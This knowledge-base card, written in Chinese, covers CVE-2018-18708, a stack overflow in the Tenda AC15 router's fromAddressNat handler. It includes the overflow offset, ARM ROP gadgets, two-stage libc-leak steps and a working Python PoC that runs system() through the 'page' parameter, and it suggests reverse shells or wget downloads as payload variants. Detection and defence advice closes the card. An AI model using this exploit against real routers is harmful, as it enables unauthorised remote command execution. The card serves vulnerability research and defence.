---
id: binary-pwn-stack-tenda-ac15-addressnat-page-sprintf-arm-rop
title: Tenda AC15 httpd fromAddressNat 的 page 参数 sprintf 栈溢出：偏移 248 的 ARM ROP 泄 libc 调 system（CVE-2018-18708）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-addressnat-page-sprintf-arm-rop
tags:
- iot
- router
- tenda
- arm
- stack-overflow
- rop
- sprintf
- cve
cve:
- CVE-2018-18708
severity: high
confidence: high
affected_versions: Tenda AC7 V15.03.06.44_CN、AC9 V15.03.05.19(6318)_CN、AC10 V15.03.06.23_CN、AC15 V15.03.05.19_CN、AC18 V15.03.05.19(6318)_CN（CVE 记录，原文图 40）
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T09:14:29+08:00'
  notes: 已对照原文并核图40/41/42/44：CVE-2018-18708 记录明确 page 参数经 fromAddressNat 的 sprintf(v6, advance/addressNatList.asp?page=%s) 溢出，v6[256] 与图41一致，偏移 248/cyclic T位说明与图42一致，命令执行 hello bkbqwq 与图44一致；exp 中 system 误写为 libc.sym[puts] 已在卡内注明；affected_versions 按图40 CVE 记录保留（AC7/AC9/AC10/AC15/AC18 五型号）；与既有 addressnat-entrys-mitinterface 卡（CVE-2020-13390，entrys/mitInterface sprintf 另一 sink 偏移 0x318）为同函数不同参数/CVE，可并列；未验证：未运行 PoC
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-addressnat-page-sprintf-arm-rop/
draft: false
kb_aliases:
- CVE-2018-18708
- Tenda fromAddressNat 溢出
- addressNat page 溢出
- Tenda AC15 栈溢出
- ARM ROP puts 泄露
---

## 一句话结论

Tenda AC15 `httpd` 的 `fromAddressNat` 把 POST 参数 `page` 直接拼进固定栈缓冲区：`sprintf(v6, "advance/addressNatList.asp?page=%s", page)`，无长度检查；`page` 超长即覆盖返回地址（偏移 248），在 ARM 上注意 CPSR 的 T 位（Thumb 地址 LSB 还原），用 libc 的 `pop {r3,pc}`（0x18298）+ `mov r0,sp; blx r3`（0x40cb8）gadget 先 `puts` 泄露 libc 基址、再二次溢出调 `system` 执行任意命令（CVE-2018-18708）。

## 原理

- **溢出点**：`fromAddressNat(int a1)` 中 `char v6[256]` 位于栈上；读取 `page` 后执行
  ```c
  v7 = (const char *)sub_2BA8C(a1, "page", "1");   // 用户可控，无长度限制
  v1 = sprintf(v6, "advance/addressNatList.asp?page=%s", v7);
  ```
  `%s` 直接写入 256 字节缓冲区，超长 `page` 线性覆盖保存寄存器与返回地址。
- **偏移测定**：用 cyclic 模式触发后 `PC=0x6361616c`（对应 cyclic 偏移），`cyclic -l 0x6361616c` 得 **248**；`mitInterface` 参数同样可携带 payload（exp 中两个字段都放 payload）。
- **CPSR T 位坑**：栈上值弹出到 PC 时，其最低位（LSB）被写入 CPSR 的 T 位（Thumb 模式位），PC 自身 LSB 置 0；若目标是 Thumb 指令，需在 gadget/函数地址上加一还原，否则跳转后指令集错乱（原文图 42/43 给出 CPSR 位图与实测。
- **两段式 ROP**：`libc_base = leaked_puts - libc.sym["puts"]`（原文以 `0x40a25cd4` 为泄露的 puts 地址）；第一段 ROP 调 `puts(<got 地址>)` 泄露 libc，返回 `fromAddressNat`/主循环再次触发；第二段用 `system_addr = libc_base + libc.sym["system"]` 与 gadget 链执行 `system("echo hello bkbqwq")`——原文 exp 里第二段误写 `libc.sym["puts"]` 作 system 偏移，实际应为 `libc.sym["system"]`（按同页其它 CVE 的 exp 与成功回显判断为笔误）。
- **gadget**：`0x18298: pop {r3, pc}` 与 `0x40cb8: mov r0, sp; blx r3` 在本固件 libc 中固定；payload 布局为 248 填充 + r3 + pc + 栈上命令串。
- **触发面**：`/goform/addressNat`，需要设备 Cookie（原文 `password=12345`）；LAN 侧默认可达。

## 触发条件

- 目标为受影响 Tenda AC 系列固件（AC7/AC9/AC10/AC15/AC18 指定版本，见 affected_versions）。
- `httpd` 的 `fromAddressNat` 可经 `/goform/addressNat` 访问，`page`（及 `mitInterface`）参数可控。
- 攻击者可访问设备 Web 管理面（LAN 侧或已暴露 WAN），并具备有效 Cookie（弱口令/默认口令常见）。
- 已知该固件 libc 的 gadget 与符号偏移（按固件版本匹配）。

## 利用步骤

1. 确认固件版本与 libc（`lib/libc.so.0`），取 `puts`/`system` 符号与 gadget 0x18298、0x40cb8。
2. cyclic 触发溢出，按 `PC` 值算偏移（本例 248）；确认 CPSR T 位与地址 LSB 处理。
3. 第一段 payload：`248 填充 + p32(pop_r3_pc) + p32(puts_got) + p32(返回地址) + p32(pop_r3_pc)+...`，经 `page` POST，读取响应/连接中的 puts 输出，算 `libc_base`。
4. 第二段 payload：`248 填充 + p32(gadget1) + p32(system) + p32(gadget2) + cmd`，`page` 与 `mitInterface` 同时携带，POST `/goform/addressNat`。
5. 命令回显或反弹 shell 验证（原文 `echo hello bkbqwq` 成功回显）。

## PoC

```python
import requests
from pwn import *

url = "http://192.168.72.140/goform/addressNat"
libc = ELF("./lib/libc.so.0")
puts_offset = libc.sym["puts"]

libc_base = 0x40a25cd4 - puts_offset          # 原文泄露的 puts 地址
system_addr = libc_base + libc.sym["system"]  # 原文此行误写 sym["puts"]，应为 system
gadget1 = libc_base + 0x18298                 # pop {r3, pc}
gadget2 = libc_base + 0x40cb8                 # mov r0, sp; blx r3
cmd = b"echo hello bkbqwq"

payload = b"a"*248 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
cookie = {"Cookie": "password=12345"}
data = {"page": payload, "mitInterface": payload}
print(requests.post(url, cookies=cookie, data=data).text)
```

## 变体与关联

- 变体：`mitInterface` 与 `page` 都可承载 payload；命令串可换成 telnetd 开启、`wget` 下载或反弹 shell。
- 关联：同固件其它接口溢出（`setMacFilterCfg`/`SetPptpServerCfg`/`setSysTimeCfg` 等）gadget 与 libc 基址复用，见同设备系列卡；CVE 编号按官方记录区分（fromAddressNat 为 CVE-2018-18708）。
- 边界：固件版本/libc 不匹配、ASLR 未关闭且无法泄露、httpd 有长度检查或参数被过滤时失效；原文在 qemu 用户模式仿真环境复现。

## 检测与防御

- 检测：`/goform/addressNat` 的 `page`/`mitInterface` 出现超长值、非 ASCII 地址（0x18/0x40 开头）、`a` 重复填充；httpd 崩溃/重启；设备向外的异常连接。
- 防御：升级 Tenda 修复固件；限制管理面到可信网段并修改默认口令；对 `page` 做长度与字符白名单；在边界设备上拦截对 `/goform/*` 的异常长参数请求。
